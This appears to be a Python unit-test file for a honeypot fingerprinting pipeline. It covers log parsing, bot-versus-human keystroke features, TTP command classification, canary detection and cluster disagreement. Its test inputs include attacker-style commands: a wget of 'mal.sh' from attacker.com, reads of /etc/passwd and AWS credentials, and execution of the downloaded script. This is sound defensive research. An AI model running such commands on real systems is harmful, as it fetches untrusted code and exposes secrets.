#!/usr/bin/env python3
"""
Automated Test Suite for Honeypot Fingerprinting Deception Network
Verifies end-to-end functionality of all pipeline stages.
"""

import unittest
from pathlib import Path
import numpy as np
import pandas as pd

from src.parse_logs import decode_ttylog, parse_cowrie_json, sessions_to_dataframe
from src.keystroke_features import extract_keystroke_features_single
from src.ttp_features import classify_command, detect_bot_to_human_handover, extract_ttp_features_single, DEFAULT_CATEGORIES
from src.honeypot_checks import HoneypotCheckAnalyzer
from src.fusion import FeatureFusionPipeline
from src.cluster import HoneypotClusterer
from src.disagreement import DisagreementEngine

class TestHoneypotPipeline(unittest.TestCase):

    def test_classify_command(self):
        cats = classify_command("cat /proc/cpuinfo", DEFAULT_CATEGORIES)
        self.assertIn("Honeypot-check", cats)

        cats_dl = classify_command("wget http://attacker.com/mal.sh", DEFAULT_CATEGORIES)
        self.assertIn("Tool Transfer", cats_dl)

        cats_exec = classify_command("./mal.sh", DEFAULT_CATEGORIES)
        self.assertIn("Execution", cats_exec)

    def test_keystroke_features_human(self):
        # Simulate human typing
        packets = [
            {"timestamp_rel": 0.0, "length": 1, "data": "u"},
            {"timestamp_rel": 0.22, "length": 1, "data": "n"},
            {"timestamp_rel": 0.45, "length": 1, "data": "a"},
            {"timestamp_rel": 0.68, "length": 1, "data": "m"},
            {"timestamp_rel": 0.90, "length": 1, "data": "e"},
            {"timestamp_rel": 1.10, "length": 1, "data": "\n"}
        ]
        session = {
            "session_id": "test_human_01",
            "duration": 5.0,
            "commands": ["uname"],
            "command_timestamps": ["2026-09-23T10:00:00Z"],
            "start_time": "2026-09-23T09:59:58Z",
            "tty_packets": packets
        }
        feat = extract_keystroke_features_single(session)
        self.assertEqual(feat["is_bot_typing"], 0)
        self.assertGreater(feat["flight_time_median"], 0.15)
        self.assertEqual(feat["keystroke_count"], 6)

    def test_keystroke_features_bot(self):
        # Simulate bot batch injection
        packets = [
            {"timestamp_rel": 0.01, "length": 25, "data": "uname -a; cat /etc/passwd"}
        ]
        session = {
            "session_id": "test_bot_01",
            "duration": 1.0,
            "commands": ["uname -a; cat /etc/passwd"],
            "tty_packets": packets
        }
        feat = extract_keystroke_features_single(session)
        self.assertEqual(feat["is_bot_typing"], 1)
        self.assertEqual(feat["paste_events_count"], 1)

    def test_ttp_features_canary(self):
        session = {
            "session_id": "test_canary_01",
            "commands": ["cat ~/.aws/credentials", "ls -la"],
            "download_urls": [],
            "file_hashes": []
        }
        feat = extract_ttp_features_single(session)
        self.assertEqual(feat["canary_triggered"], 1)
        self.assertGreaterEqual(feat["total_commands"], 2)

    def test_honeypot_checks_analyzer(self):
        analyzer = HoneypotCheckAnalyzer()
        cmds = ["uname -a", "cat /proc/cpuinfo", "uptime", "free"]
        res = analyzer.analyze_session(cmds)
        self.assertGreaterEqual(res["check_count"], 3)
        self.assertGreater(res["evasion_awareness_score"], 0.5)

    def test_disagreement_engine(self):
        engine = DisagreementEngine()
        # Case: all agree
        score_agree = {"session_id": "s1", "timing_cluster": 1, "ttp_cluster": 1, "fused_cluster": 1}
        res_agree = engine.evaluate_disagreement(score_agree)
        self.assertEqual(res_agree["disagreement_score"], 0)
        self.assertEqual(res_agree["badge"], "CONGRUENT")

        # Case: all differ
        score_diff = {"session_id": "s2", "timing_cluster": 0, "ttp_cluster": 1, "fused_cluster": 2}
        res_diff = engine.evaluate_disagreement(score_diff)
        self.assertEqual(res_diff["disagreement_score"], 2)
        self.assertEqual(res_diff["badge"], "HIGH_DISAGREEMENT")

if __name__ == "__main__":
    unittest.main()
